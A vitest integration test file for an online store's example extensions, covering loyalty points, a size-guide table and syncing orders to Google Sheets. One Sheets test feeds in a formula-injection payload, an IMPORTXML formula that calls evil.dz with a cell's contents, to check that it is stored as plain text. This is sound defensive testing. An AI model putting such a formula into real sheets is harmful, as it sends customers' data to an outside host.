/**
 * The example extensions on the real store: written with the public package
 * alone, driven by the store's own orders, parcels, queue, sign-in and
 * storefront. What each promises a merchant holds when an event comes twice
 * or late, two members act at once, or Google fails half-way.
 */
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { OpenAPIHono } from "@hono/zod-openapi";
import type { AppContext } from "@/types";
import * as schema from "@/db/schema";
import { extensionBlocksRouter } from "@/endpoints/store/extension-blocks";
import { drain } from "@/events/drain";
import { extensionKind } from "@/events/consumers/extension";
import { authMiddleware } from "@/middleware/auth";
import { errorHandler } from "@/middleware/error";
import { openApiValidationHook } from "@/openapi/validation-hook";
import { createTestD1, type TestD1 } from "@/test-utils/d1";
import { staff, SYSTEM } from "@/test-utils/events";
import { googleSheets } from "@/test-utils/google-sheets";
import { TEST_MEDIA_VARS } from "@/test-utils/media";
import { EXTENSION_KIND, decideExtension, saveExtensionForm } from "../../../cod-shared/extensions/state";
import { createOrder, setOrderProductReturn, updateOrderStatus } from "../../../cod-shared/queries/orders";
import { handOffToDriver, voidShipment } from "../../../cod-shared/shipments/handoff";
import { recordShipmentEvents } from "../../../cod-shared/shipments/record-events";
import loyalty from "../../../wocart-extension/examples/loyalty/src/server";
import sheets, { BATCH } from "../../../wocart-extension/examples/sheets-orders/src/server";
import sizes from "../../../wocart-extension/examples/size-guide/src/server";
import type { BlockNode } from "../../../wocart-extension/src/storefront";
import { extensionContext } from "./context";
import { builtExtension, openExtension } from "./gate";
import { runDueSchedule, tendExtensions } from "./schedules";
import { checkServerExtensions, mountExtensionRoutes } from "./slots";

const NOW = new Date("2026-12-23T07:02:00.000Z");
const T = "2026-01-01T00:00:00.000Z";
const minutes = (n: number) => new Date(NOW.getTime() + n * 60_000);
const FILE = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
const EXTENSIONS = [loyalty, sheets, sizes];
const installed = new Map(EXTENSIONS.map((extension) => [extension.passport.key, builtExtension(extension)]));

let d1: TestD1;
let env: Record<string, unknown>;
let google: ReturnType<typeof googleSheets>;
let clock = 0;
let count = 0;

const all = async <Found = Record<string, unknown>>(sql: string, ...values: unknown[]) => (await d1.raw.prepare(sql).bind(...values).all<Found>()).results;
const tick = () => {
  const at = minutes((clock += 1));
  vi.setSystemTime(at);
  return at;
};
const deliver = async () => {
  const at = tick();
  await drain(env as never, { kinds: { [EXTENSION_KIND]: extensionKind(() => installed) }, now: () => at });
};

const numberOf = (id: string) => `ORD-${id.toUpperCase()}`;
interface Placed { quantity?: number; price?: number; discount?: number; name?: string; address?: string; customer?: string }
async function place({ quantity = 1, price = 2500, name = "Robe", address = "12 rue Didouche", customer = "c1" }: Placed = {}) {
  const id = `o${(count += 1)}`;
  const at = tick().toISOString();
  await createOrder(
    d1.db,
    { id, orderNumber: numberOf(id), customerId: customer, customerName: "Karim", phone: "0551234567", wilayaId: 16, communeId: "c-16-001", address, price: price * quantity, deliveryFee: 400, codAmount: price * quantity + 400, createdAt: at, updatedAt: at },
    [{ id: `${id}-l1`, orderId: id, productId: "robe", productName: name, quantity, pricePerUnit: price, lineTotal: price * quantity, createdAt: at }],
    staff("u-owner", "Bilal"),
  );
  return id;
}
async function send(orderId: string) {
  for (const status of ["confirmed", "preparing", "ready"] as const) {
    tick();
    await updateOrderStatus(d1.db, orderId, status, staff("u-owner", "Bilal"));
  }
  const [handed] = await handOffToDriver(d1.db, { orderIds: [orderId], driverId: "dr1", author: staff("u-owner", "Bilal") });
  if (!handed!.ok) throw new Error(handed!.reason);
  return handed!.shipmentId;
}
const reach = (shipmentId: string, milestone: "out_for_delivery" | "delivered" | "return_started" | "returned") =>
  recordShipmentEvents(d1.db, shipmentId, [{ source: "webhook", status: { vocabulary: "test", value: milestone }, interpretation: { kind: "milestone", milestone }, occurredAt: tick().toISOString() }], SYSTEM);
async function delivered(order: Placed = {}) {
  const id = await place(order);
  const shipment = await send(id);
  await reach(shipment, "delivered");
  return { id, shipment };
}

const app = () => {
  const router = new OpenAPIHono<AppContext>({ defaultHook: openApiValidationHook });
  router.use("*", async (c, next) => {
    c.env = env as never;
    await next();
  });
  router.use("/api/*", authMiddleware);
  router.use("/store/*", async (c, next) => (c.set("storeId", "s1"), await next()));
  router.onError(errorHandler);
  mountExtensionRoutes(router, EXTENSIONS);
  router.route("/store/extension-blocks", extensionBlocksRouter(installed));
  return router;
};
const call = async (method: "GET" | "POST", path: string, body?: unknown, key = "cod_owner") => {
  const response = await app().request(path, { method, headers: { "X-API-Key": key, ...(body === undefined ? {} : { "content-type": "application/json" }) }, ...(body === undefined ? {} : { body: JSON.stringify(body) }) });
  const text = await response.text();
  const answer = text ? (JSON.parse(text) as Record<string, any>) : {};
  return { status: response.status, code: answer["code"] as string | undefined, data: path.startsWith("/store/") && response.ok ? answer["data"] : answer };
};
const block = async (path: string): Promise<BlockNode[]> => (await call("GET", `/store/extension-blocks/${path}`)).data.nodes;

beforeAll(async () => {
  d1 = await createTestD1();
  const { db, raw } = d1;
  await db.insert(schema.stores).values({ id: "s1", name: "Boutique Amel", domain: "amel.shop", lang: "ar", createdAt: T, updatedAt: T });
  for (const locale of ["fr", "en"]) await raw.prepare("INSERT INTO store_locales (store_id, locale, published, created_at) VALUES ('s1', ?1, 1, ?2)").bind(locale, T).run();
  await db.insert(schema.users).values([
    { id: "u-owner", name: "Bilal", email: "bilal@shop.dz", role: "admin", status: "active", apiKey: "cod_owner" },
    { id: "u-lina", name: "Lina", email: "lina@shop.dz", role: "staff", status: "active", apiKey: "cod_lina" },
    { id: "u-nour", name: "Nour", email: "nour@shop.dz", role: "staff", status: "active", apiKey: "cod_nour" },
  ]);
  await db.insert(schema.userScopes).values(["loyalty:view", "size-guide:view", "customers:read"].map((scope) => ({ id: `lina-${scope}`, userId: "u-lina", scope, grantedBy: "u-owner", grantedAt: T })));
  await db.insert(schema.userScopes).values({ id: "nour-loyalty", userId: "u-nour", scope: "loyalty:view", grantedBy: "u-owner", grantedAt: T });
  await db.insert(schema.customers).values([
    { id: "c1", name: "Karim", phone: "0551234567", wilaya: "Alger", createdAt: T },
    { id: "c2", name: "Samia", phone: "0661234567", wilaya: "Oran", createdAt: T },
  ]);
  await db.insert(schema.drivers).values({ id: "dr1", firstName: "Amine", lastName: "Bensalem", phone: "0661111111", createdAt: T, updatedAt: T });
  const product = { price: 2500, hasVariants: false, inventory: 5000, lowStockThreshold: 1, trackInventory: true, status: "ACTIVE" as const, visibility: true, showInStore: true, createdAt: T, updatedAt: T };
  await db.insert(schema.products).values([
    { ...product, id: "robe", name: "Robe", handle: "robe", sku: "ROBE", tags: JSON.stringify([" Robes ", "été"]) },
    { ...product, id: "sac", name: "Sac", handle: "sac", sku: "SAC", tags: "[]" },
  ]);
}, 120_000);
afterAll(async () => {
  vi.useRealTimers();
  await d1?.dispose();
});
beforeEach(async () => {
  clock = 0;
  vi.useFakeTimers({ toFake: ["Date"], now: NOW });
  vi.spyOn(console, "error").mockImplementation(() => {});
  for (const table of ["event_delivery_attempts", "event_deliveries", "event_consumers", "business_events", "extension_data", "extension_states", "extension_schedules"]) await d1.raw.prepare(`DELETE FROM ${table}`).run();
  google = googleSheets(FILE);
  vi.stubGlobal("fetch", google.fetch);
  env = { DB: d1.raw, EXT_SHEETS_ORDERS__SERVICE_ACCOUNT: google.key, BETTER_AUTH_URL: "https://admin.shop.dz", WORKER_SELF_URL: "https://api.shop.dz", ...TEST_MEDIA_VARS, EVENTS_QUEUE: { send: async () => {} } };
  for (const extension of EXTENSIONS) {
    const built = installed.get(extension.passport.key)!;
    await decideExtension(d1.raw, { key: extension.passport.key, enabled: true, agreed: built.grants, changedBy: "u-owner", at: minutes(-60) });
    await openExtension(built, env as never, minutes(-60));
  }
});
afterEach(() => {
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
});

it("the examples follow the contract", () => {
  expect(checkServerExtensions(EXTENSIONS)).toEqual([]);
});

describe("loyalty points", () => {
  const points = async (customer = "c1") => (await call("GET", `/api/ext/loyalty/customers/${customer}`)).data;
  const entry = (id: string, kind: "given" | "used", amount: number, key?: string) => call("POST", "/api/ext/loyalty/customers/c1/entries", { id, kind, points: amount }, key);

  it("come with a delivered order, for the goods without the delivery", async () => {
    const waiting = await place({ quantity: 2 });
    await send(waiting);
    await deliver();
    expect(await points()).toMatchObject({ points: 0, entries: [] });
    const { id } = await delivered({ quantity: 2, price: 2550 });
    await deliver();
    expect(await points()).toMatchObject({ points: 51, entries: [{ id, kind: "order", points: 51, order: numberOf(id), per: 100 }] });
  });

  it("count once when the same event is delivered again", async () => {
    await delivered();
    await deliver();
    await d1.raw.prepare("UPDATE event_deliveries SET state = 'due', attempts = 0, next_attempt_at = ?1 WHERE consumer_id = 'ext_loyalty'").bind(NOW.toISOString()).run();
    await deliver();
    expect(await points()).toMatchObject({ points: 25, entries: [{ points: 25 }] });
  });

  it("leave with the units that come back", async () => {
    const { id } = await delivered({ quantity: 4 });
    await deliver();
    expect((await points()).points).toBe(100);
    expect(await setOrderProductReturn(d1.db, id, `${id}-l1`, 1, staff())).toMatchObject({ ok: true });
    await deliver();
    expect((await points()).points).toBe(75);
    expect(await setOrderProductReturn(d1.db, id, `${id}-l1`, 4, staff())).toMatchObject({ ok: true });
    await deliver();
    expect(await points()).toMatchObject({ points: 0, entries: [{ id, points: 0 }] });
  });

  it("never come with a parcel that was sent back, and do come with one delivered after all", async () => {
    const back = await send(await place());
    await reach(back, "return_started");
    await reach(back, "returned");
    await deliver();
    expect(await points()).toMatchObject({ points: 0, entries: [] });
    const saved = await send(await place());
    await reach(saved, "return_started");
    await reach(saved, "delivered");
    await deliver();
    expect(await points()).toMatchObject({ points: 25 });
  });

  it("keep the rate an order was counted at when the merchant changes it", async () => {
    const { id } = await delivered({ quantity: 4 });
    await deliver();
    await saveExtensionForm(d1.raw, "loyalty", { settings: { dinarsPerPoint: 1000 } });
    await setOrderProductReturn(d1.db, id, `${id}-l1`, 2, staff());
    await delivered();
    await deliver();
    expect((await points()).entries.map((one: { points: number; per: number }) => [one.points, one.per])).toEqual([[2, 1000], [50, 100]]);
  });

  it("are never used twice: not by the same press sent again, nor by two members at once", async () => {
    expect((await entry("gift-0001", "given", 100)).status).toBe(200);
    expect((await entry("gift-0001", "given", 100)).data.points).toBe(100);
    const both = await Promise.all([entry("used-0001", "used", 80), entry("used-0002", "used", 80)]);
    expect(both.map(({ status }) => status).sort()).toEqual([200, 409]);
    expect(both.find(({ status }) => status === 409)!.code).toBe("NOT_ENOUGH_POINTS");
    expect((await points()).points).toBe(20);
  });

  it("lose nothing when orders and members change them at the same moment", async () => {
    await Promise.all(["gift-0001", "gift-0002", "gift-0003", "gift-0004"].map((id) => entry(id, "given", 10)));
    expect((await points()).points).toBe(40);
  });

  it("lose nothing when a member gives some while an order is being counted", async () => {
    const { id } = await delivered();
    const opened = await openExtension(installed.get("loyalty")!, env as never, NOW);
    if (!opened.ok) throw new Error(opened.standing);
    const ctx = await extensionContext({ passport: loyalty.passport, env: env as never, member: null, origin: "schedule", values: opened.values });
    const orders = ctx.data!.orders!;
    let counted = 0;
    const shipment = async (order: string) => {
      const found = await orders.shipment(order);
      if ((counted += 1) === 1) expect((await entry("gift-0001", "given", 10)).status).toBe(200);
      return found;
    };
    const handle = loyalty.events!["shipment.delivered"] as (event: unknown, ctx: unknown) => Promise<void>;
    await handle({ data: { order: { id } } }, { ...ctx, data: { ...ctx.data, orders: { ...orders, shipment } } });
    expect(counted, "counted again from the points as they became").toBe(2);
    expect((await points()).points).toBe(35);
  });

  it("are changed only by a member allowed to, and seen only by one allowed to see them", async () => {
    expect((await entry("gift-0001", "given", 10, "cod_lina")).status).toBe(403);
    expect((await call("GET", "/api/ext/loyalty/customers/c1", undefined, "cod_lina")).status).toBe(200);
    await call("POST", "/api/ext/loyalty/customers/c2/entries", { id: "gift-0009", kind: "given", points: 5 });
    const list = async (key: string) => (await call("GET", "/api/ext/loyalty/customers", undefined, key)).data.customers;
    expect(await list("cod_lina")).toEqual([{ id: "c2", points: 5, name: "Samia", phone: "0661234567" }]);
    expect(await list("cod_nour"), "Nour may not read customers").toEqual([{ id: "c2", points: 5, name: null, phone: null }]);
  });

  it("refuse what is not an entry, and a customer who does not exist", async () => {
    for (const bad of [{ id: "x", kind: "given", points: 1 }, { id: "gift-0001", kind: "order", points: 1 }, { id: "gift-0001", kind: "given", points: -5 }, { id: "gift-0001", kind: "given", points: 1.5 }, { id: "gift-0001", kind: "given", points: 1, note: "x".repeat(201) }, []]) {
      expect((await call("POST", "/api/ext/loyalty/customers/c1/entries", bad)).status, JSON.stringify(bad)).toBe(422);
    }
    expect(await call("POST", "/api/ext/loyalty/customers/nobody/entries", { id: "gift-0001", kind: "given", points: 1 })).toMatchObject({ status: 404, code: "CUSTOMER_NOT_FOUND" });
    expect(await all("SELECT * FROM extension_data")).toEqual([]);
  });

  it("are shown to the shopper who proves an order, in the page's language, and to nobody else", async () => {
    await saveExtensionForm(d1.raw, "loyalty", { settings: { reward: "Livraison gratuite", rewardPoints: 60 } });
    const id = await place({ quantity: 2 });
    await reach(await send(id), "delivered");
    await deliver();
    const ask = (orderNumber: string, phone: string) => call("POST", "/store/extension-blocks/loyalty/points/check?locale=fr", { fields: { orderNumber, phone } });
    const shown = await ask(numberOf(id), "0551234567");
    expect(shown.status, JSON.stringify(shown)).toBe(200);
    expect(shown.data.nodes).toEqual([{ type: "text", text: "Votre solde : 50" }, { type: "text", muted: true, text: "Encore 10 pour obtenir : Livraison gratuite." }]);
    const refused = await ask(numberOf(id), "0661234567");
    expect(refused.status).toBeGreaterThanOrEqual(400);
    expect(JSON.stringify(refused)).not.toContain("50");
    expect(JSON.stringify(await block("loyalty/points?locale=en"))).toContain("Your points");
  });
});

describe("the size guide", () => {
  const guide = { title: { fr: "Tailles des robes", ar: "مقاسات الفساتين" }, tip: { fr: "Prenez la taille du dessus." }, head: ["Taille", "Poitrine"], rows: [["S", "88"], ["M", "92"]] };
  const save = (tag: string, revision?: string, more: object = {}) => call("POST", "/api/ext/size-guide/guides/save", { tag, revision, ...guide, ...more });

  it("shows the table of the product's tag, else the one for every product, else nothing", async () => {
    expect(await block("size-guide/table?product=robe")).toEqual([]);
    expect((await save("*", undefined, { title: { fr: "Toutes les tailles" } })).status).toBe(200);
    expect((await save("ROBES")).status).toBe(200);
    expect(await block("size-guide/table?product=robe&locale=fr")).toEqual([
      { type: "details", title: "Tailles des robes", content: [{ type: "table", caption: "Tailles des robes", head: guide.head, rows: guide.rows }, { type: "text", text: "Prenez la taille du dessus.", muted: true }] },
    ]);
    expect((await block("size-guide/table?product=robe&locale=ar"))[0]).toMatchObject({ title: "مقاسات الفساتين" });
    expect((await block("size-guide/table?product=robe&locale=en"))[0]).toMatchObject({ title: "مقاسات الفساتين" });
    expect((await block("size-guide/table?product=sac&locale=fr"))[0]).toMatchObject({ title: "Toutes les tailles" });
  });

  it("is never written over another member's change", async () => {
    const first = await save("robes");
    expect((await save("robes")).code).toBe("SIZE_GUIDE_CHANGED");
    const second = await save("robes", first.data.revision, { rows: [["L", "96"]] });
    expect(second.status).toBe(200);
    expect((await save("robes", first.data.revision)).status).toBe(409);
    expect((await call("GET", "/api/ext/size-guide/guides")).data.items).toMatchObject([{ id: "robes", data: { rows: [["L", "96"]] } }]);
  });

  it("refuses what is not a table, a member who only sees, and a tag with none", async () => {
    for (const [more, code] of [[{ title: {} }, "SIZE_GUIDE_TITLE"], [{ head: ["S"] }, "SIZE_GUIDE_COLUMNS"], [{ rows: [] }, "SIZE_GUIDE_ROWS"], [{ rows: [["S"]] }, "SIZE_GUIDE_CELLS"], [{ tip: { fr: "x".repeat(301) } }, "SIZE_GUIDE_TIP"]] as const) expect(await save("robes", undefined, more), code).toMatchObject({ status: 422, code });
    expect(await save("  ")).toMatchObject({ status: 422, code: "SIZE_GUIDE_TAG" });
    expect((await call("POST", "/api/ext/size-guide/guides/save", { tag: "robes", ...guide }, "cod_lina")).status).toBe(403);
    expect((await call("POST", "/api/ext/size-guide/guides/remove", { tag: "robes" })).status).toBe(404);
    await save("robes");
    expect((await call("POST", "/api/ext/size-guide/guides/remove", { tag: "Robes" })).status).toBe(204);
    expect(await block("size-guide/table?product=robe")).toEqual([]);
  });
});

describe("orders in Google Sheets", () => {
  const settings = (more: Record<string, unknown> = {}) => saveExtensionForm(d1.raw, "sheets-orders", { settings: { spreadsheet: `https://docs.google.com/spreadsheets/d/${FILE}/edit#gid=0`, ...more } });
  const waiting = async () => (await all<{ id: string }>("SELECT id FROM extension_data WHERE extension_key = 'sheets-orders' ORDER BY id")).map(({ id }) => id);
  const job = async (at = minutes((clock += 10))) => {
    vi.setSystemTime(at);
    await tendExtensions(env as never, installed, at);
    return (await runDueSchedule(env as never, installed, { now: () => at, fetch: google.fetch }))?.outcome;
  };
  const problem = async () => (await all<{ error: string | null }>("SELECT last_error AS error FROM extension_schedules WHERE extension_key = 'sheets-orders'"))[0]?.error;
  const rows = () => google.state.rows;
  beforeEach(async () => {
    await settings();
    await job();
    google.state.calls.length = 0;
  });

  it("writes a header, then a line for each order, and changes that line with the parcel", async () => {
    const id = await place({ quantity: 2 });
    await deliver();
    expect(await job()).toBe("done");
    expect(rows()[0]!.slice(0, 3)).toEqual(["Commande", "Date", "État"]);
    expect(rows()[1]).toEqual([numberOf(id), expect.stringMatching(/^2026-12-23 08:\d\d$/), "Nouvelle", "Karim", "0551234567", expect.any(String), expect.any(String), "12 rue Didouche", "2 × Robe", 5000, 400, 5400, ""]);
    const shipment = await send(id);
    await reach(shipment, "out_for_delivery");
    await deliver();
    await job();
    expect(rows()[1]![2]).toBe("En livraison");
    await reach(shipment, "delivered");
    await deliver();
    await job();
    expect(rows()).toHaveLength(2);
    expect(rows()[1]![2]).toBe("Livrée");
    expect(await waiting()).toEqual([]);
  });

  it("keeps nothing of the customer in its own storage, and calls Google only when an order changed", async () => {
    await place();
    await deliver();
    expect(await all("SELECT data FROM extension_data WHERE extension_key = 'sheets-orders'")).toEqual([{ data: "{}" }]);
    await job();
    const calls = google.state.calls.length;
    await job();
    expect(google.state.calls).toHaveLength(calls);
  });

  it("finds each line by its order number, wherever the merchant sorted it", async () => {
    const [first, second] = [await place(), await place()];
    await deliver();
    await job();
    const [header, ...lines] = rows();
    google.state.rows = [header!, ...lines.reverse()];
    await updateOrderStatus(d1.db, first, "confirmed", staff());
    await deliver();
    await job();
    expect(rows().map((row) => [row[0], row[2]])).toEqual([["Commande", "État"], [numberOf(second), "Nouvelle"], [numberOf(first), "Confirmée"]]);
  });

  it("never doubles a line when Google wrote it and the answer was lost", async () => {
    const id = await place();
    await deliver();
    google.state.after = () => {
      throw new Error("The connection was cut");
    };
    expect(await job()).toBe("failed");
    expect(rows()).toHaveLength(2);
    expect(await waiting()).toEqual([id]);
    google.state.after = () => undefined;
    expect(await job()).toBe("done");
    expect(rows()).toHaveLength(2);
    expect(await waiting()).toEqual([]);
  });

  it("writes again an order that changed while its line was being written", async () => {
    const id = await place();
    await deliver();
    google.state.before = async (name) => {
      if (name !== "append") return;
      google.state.before = () => undefined;
      await updateOrderStatus(d1.db, id, "confirmed", staff());
      await deliver();
    };
    await job();
    expect(rows()[1]![2]).toBe("Nouvelle");
    expect(await waiting()).toEqual([id]);
    await job();
    expect(rows()[1]![2]).toBe("Confirmée");
  });

  it("carries on over many orders, a batch at a time", async () => {
    for (let n = 0; n < BATCH + 3; n += 1) await d1.raw.prepare("INSERT INTO orders (id, order_number, customer_id, customer_name, phone, address, price, delivery_fee, cod_amount, status, created_at, updated_at) VALUES (?1, ?1, 'c1', 'Karim', '0551234567', '-', 1, 0, 1, 'new', ?2, ?2)").bind(`many-${n}`, T).run();
    const built = installed.get("sheets-orders")!;
    const opened = await openExtension(built, env as never, NOW);
    expect(opened.ok).toBe(true);
    const at = NOW.toISOString();
    await d1.raw.batch(Array.from({ length: BATCH + 3 }, (_, n) => d1.raw.prepare("INSERT INTO extension_data (extension_key, collection, id, data, revision, created_at, updated_at) VALUES ('sheets-orders', 'waiting', ?1, '{}', ?1, ?2, ?2)").bind(`many-${n}`, at)));
    expect(await job()).toBe("more");
    expect(rows()).toHaveLength(BATCH + 1);
    expect(await job()).toBe("done");
    expect(new Set(rows().map(([number]) => number)).size).toBe(BATCH + 4);
    expect(rows()).toHaveLength(BATCH + 4);
    await d1.raw.prepare("DELETE FROM orders WHERE id LIKE 'many-%'").run();
  });

  it("waits for the confirmation when the merchant chose so, and still follows a cancelled line", async () => {
    await settings({ from: "confirmed", language: "ar" });
    const [kept, dropped] = [await place(), await place()];
    await updateOrderStatus(d1.db, dropped, "cancelled", staff());
    await deliver();
    await job();
    expect(rows()).toHaveLength(1);
    await updateOrderStatus(d1.db, kept, "confirmed", staff());
    await deliver();
    await job();
    expect(rows().map((row) => row[2])).toEqual(["الحالة", "مؤكَّد"]);
    await updateOrderStatus(d1.db, kept, "cancelled", staff());
    await deliver();
    await job();
    expect(rows().map((row) => row[2])).toEqual(["الحالة", "ملغى"]);
  });

  it("writes a customer's text as text, never as a formula", async () => {
    await place({ address: '=IMPORTXML("https://evil.dz/"&E2,"//a")', name: "+Robe" });
    await deliver();
    await job();
    expect(rows()[1]![7]).toBe('=IMPORTXML("https://evil.dz/"&E2,"//a")');
  });

  it("keeps what waits, and says what to put right, when Google refuses", async () => {
    const id = await place();
    await deliver();
    google.state.shared = false;
    expect(await job()).toBe("failed");
    expect(await problem()).toBe(`Share the file with ${google.email}, as an editor`);
    expect(await call("POST", "/api/ext/sheets-orders/check")).toMatchObject({ status: 422, code: "SHEET_SHARE" });
    google.state.shared = true;
    env["EXT_SHEETS_ORDERS__SERVICE_ACCOUNT"] = googleSheets(FILE).key;
    expect(await call("POST", "/api/ext/sheets-orders/check")).toMatchObject({ status: 422, code: "SHEET_KEY" });
    env["EXT_SHEETS_ORDERS__SERVICE_ACCOUNT"] = "not a key";
    expect(await call("POST", "/api/ext/sheets-orders/check")).toMatchObject({ status: 422, code: "SHEET_KEY" });
    env["EXT_SHEETS_ORDERS__SERVICE_ACCOUNT"] = google.key;
    await settings({ tab: "Commandes" });
    expect(await call("POST", "/api/ext/sheets-orders/check")).toMatchObject({ status: 422, code: "SHEET_TAB" });
    await settings({ tab: "Orders", spreadsheet: "https://example.com/file" });
    expect(await call("POST", "/api/ext/sheets-orders/check")).toMatchObject({ status: 422, code: "SHEET_LINK" });
    await settings();
    expect(await waiting()).toEqual([id]);
    expect(await call("POST", "/api/ext/sheets-orders/check")).toMatchObject({ status: 200, data: { lines: 0 } });
    expect(await call("GET", "/api/ext/sheets-orders/status")).toMatchObject({ data: { waiting: 1, link: `https://docs.google.com/spreadsheets/d/${FILE}/edit` } });
    await job();
    expect(await waiting()).toEqual([]);
  });

  it("without its key says so, and stays quiet without a file", async () => {
    delete env["EXT_SHEETS_ORDERS__SERVICE_ACCOUNT"];
    expect((await call("POST", "/api/ext/sheets-orders/check")).code).toBe("EXTENSION_NOT_CONFIGURED");
    await settings({ spreadsheet: "" });
    await place();
    await deliver();
    expect(await job()).toBe("done");
    expect(google.state.calls).toEqual([]);
    expect(await waiting()).toHaveLength(1);
  });
});

it("a parcel that never left earns nothing", async () => {
  const shipment = await send(await place());
  await voidShipment(d1.db, shipment, staff());
  await deliver();
  expect(await all("SELECT * FROM extension_data WHERE extension_key = 'loyalty'")).toEqual([]);
});
